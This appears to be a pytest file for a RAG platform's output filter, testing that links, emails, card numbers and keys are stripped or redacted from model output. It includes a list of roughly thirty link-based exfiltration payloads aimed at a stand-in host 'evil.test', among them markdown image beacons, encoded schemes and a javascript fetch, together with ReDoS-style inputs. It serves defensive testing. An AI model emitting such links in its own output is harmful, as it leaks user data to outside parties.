"""Output filter: no URL from model output survives (markdown, HTML, bare); text and ids stay."""

import pytest

from rag_platform.services.generation.guardrails import LINK, filter_output

URL_BITS = ("evil.test", "attacker", "SECRET", "http", "//")
ATTACKS = [
    "![x](http://evil.test/p.png?q=SECRET)",
    "[click](http://evil.test/a?d=SECRET)",
    "![x](HTTP://EVIL.TEST/p.png?q=SECRET)",  # uppercase
    "[![a](http://evil.test/i?q=SECRET)](http://evil.test/v?q=SECRET)",  # nested
    "[![![a](http://evil.test/1)](http://evil.test/2)](http://evil.test/3?SECRET)",
    "[a](\nhttp://evil.test/y?SECRET\n)",  # split across lines
    "![x](http://evil.test/\np.png?SECRET)",
    "[t][1]\n\n[1]: http://evil.test/s?SECRET",  # reference style
    "[t][ref]\n[ref]:   //evil.test/s?SECRET",
    "<https://evil.test/a?SECRET>",  # autolink
    "<HTTP://EVIL.TEST/a?SECRET>",
    '<img src="http://evil.test/p.png?SECRET">',  # raw HTML
    "<IMG SRC=//evil.test/p.png?SECRET onerror=x>",
    "<a href='http://evil.test/?SECRET'>click</a>",
    "<A HREF=evil.test/x?SECRET>click</A>",
    "see evil.test/steal?d=SECRET",  # scheme-less
    "see www.evil.test/x",
    "load //evil.test/p.png?SECRET",  # protocol-relative
    "%68ttp://evil.test/a?SECRET",  # percent-encoded scheme
    "h​ttps://evil.test/a?SECRET",  # zero-width split
    "［ｔ］（http://evil.test/a?SECRET）",  # full-width brackets
    "［![x］（http://evil.test/a?SECRET）",
    "[t](evil.test/p?SECRET)",  # scheme-less target
    "[t](//evil.test/p?SECRET)",
    '![x](http://evil.test/p.png?q=SECRET "title")',
    "[t](http://evil.test/a_(b)?SECRET)",  # parentheses in the URL
    "javascript:fetch('//evil.test/'+SECRET)",
    "data:text/html;base64,SECRET",
    "ftp://evil.test/SECRET",
]


@pytest.mark.parametrize("attack", ATTACKS)
def test_no_url_survives(attack: str) -> None:
    out = filter_output(f"Meals are $45 per day. {attack} Receipts are required.")
    assert out.counts.get(LINK)
    low = out.text.lower()
    assert "evil.test" not in low and "secret" not in low.replace("[secret]", "")
    assert "http" not in low and "//" not in out.text and "data:text" not in low
    assert "Meals are $45 per day." in out.text and "Receipts are required." in out.text


def test_visible_text_of_a_link_is_kept() -> None:
    assert filter_output("see [the policy](http://evil.test/x) now").text == "see the policy now"
    assert filter_output("<a href='//e.test'>click</a>").text == "click"


@pytest.mark.parametrize(
    "text",
    [
        "Meals are reimbursed up to $45 per day. Receipts are required.",
        "Per section 3.2, e.g. travel, i.e. flights [p1] and [c1-2] are covered at 50% of $1,200.",
        "Approval needs 2 signatures (see policy) and a manager (or delegate).",
        "Contact the finance team; hours are 9:00 to 17:30. Ratio is 1:2.",
        "Line one.\nLine two with a list:\n- item\n- item two",
    ],
)
def test_normal_text_is_untouched(text: str) -> None:
    out = filter_output(text)
    assert out.text == text and LINK not in out.counts


def test_filter_can_be_switched_off() -> None:
    from rag_platform.guardrail_settings import GuardrailSettings

    raw = "![x](http://evil.test/p)"
    assert filter_output(raw, settings=GuardrailSettings(guard_output_filter=False)).text == raw


def test_pathological_input_is_fast() -> None:
    import time

    t = time.perf_counter()
    filter_output("[" * 20_000 + "](" * 5_000 + "a" * 50_000)
    filter_output("[a](" + "(" * 20_000)
    filter_output("<img " * 20_000)
    assert time.perf_counter() - t < 5


def test_unterminated_html_tag_drops_the_rest_of_the_line() -> None:
    out = filter_output("Meals are $45 per day. <img src=http://evil.test/p.png?SECRET").text
    assert out == "Meals are $45 per day. "


# ---- review round 1: PII next to links, false positives, linear time ----------------------


@pytest.mark.parametrize(
    "text",
    [
        "Contact jane.doe@acme.com today",
        "Mail jane.doe@acme.co.uk or bob_smith@sub.example.org now",
        "jane.doe@example.test",
        "<jane.doe@acme.com>",
    ],
)
def test_email_is_fully_redacted_and_counted(text: str) -> None:
    out = filter_output(text)
    assert "jane" not in out.text and "bob" not in out.text and "@" not in out.text
    assert "acme" not in out.text and "example" not in out.text
    assert out.counts.get("[EMAIL]", 0) >= 1 and "[EMAIL]" in out.text


def test_pii_and_secrets_next_to_links_are_still_redacted() -> None:
    out = filter_output(
        "See [x](http://evil.test/a) call 212-555-0100 mail jane.doe@acme.com "
        "card 4111 1111 1111 1111 key sk-abcdefghijklmnopqrstuvwx and evil.test/p?q=1"
    )
    t = out.text
    for leak in ("212-555", "jane", "acme", "4111", "sk-abc", "evil.test"):
        assert leak not in t
    assert {"[EMAIL]", "[PHONE]", "[CARD]", "[SECRET]", LINK} <= set(out.counts)


@pytest.mark.parametrize(
    "text",
    [
        "array[0](x) is not a link",  # documented: code-like adjacency is treated as a link
    ],
)
def test_adjacent_brackets_parens_are_treated_as_a_link(text: str) -> None:
    assert "(x)" not in filter_output(text).text


@pytest.mark.parametrize(
    "text",
    [
        "a[i] (note) and b [2] (see p. 4)",
        "[1]",
        "[doc-1, chunk 2] says (p. 4) that [p1] applies",
        "Compare [1] with [2] (both apply) and f (x) = [y]",
        "version 2.0.1 of section 3.4.5 costs $1.50",
    ],
)
def test_bracket_and_paren_false_positives_are_untouched(text: str) -> None:
    assert filter_output(text).text == text


ADVERSARIAL = {
    "dots": "a." * 10_000,
    "dots2": "a.b" * 7_000,
    "hyphens": "a1-" * 7_000,
    "label_hyphen_dots": "a-." * 7_000,
    "brackets": "[" * 20_000,
    "brackets2": "[a" * 10_000,
    "brackets3": "[a](" * 5_000,
    "close_brackets": "]" * 20_000 + "[" * 20_000,
    "parens": "(" * 20_000,
    "parens2": "[a](" + "(x" * 10_000,
    "lt": "<" * 20_000,
    "lt_tag": "<a " * 7_000,
    "lt_http": "<http:" * 4_000,
    "at": "@" * 20_000,
    "at_dots": "a@b." * 5_000,
    "pct": "%" * 20_000,
    "pct2": "%4" * 10_000,
    "zwsp": "​" * 20_000,
    "zwsp_url": "h​t​t​p" * 3_000,
    "scheme": "a" * 20_000 + ":",
    "scheme_ws": "a:" + " " * 20_000,
    "slashes": "/" * 20_000,
    "colon_slash": ":/" * 10_000,
    "ref_defs": "[a]: " * 4_000,
    "words": "Meals are reimbursed up to $45 per day. " * 500,
}


@pytest.mark.parametrize("name", sorted(ADVERSARIAL))
def test_every_link_regex_is_fast_on_adversarial_input(name: str) -> None:
    import time

    from rag_platform.services.generation.guardrails import neutralise_links

    data = ADVERSARIAL[name]
    t = time.perf_counter()
    neutralise_links(data)
    filter_output(data)
    assert time.perf_counter() - t < 0.5, name  # two passes each; generous for CI machines
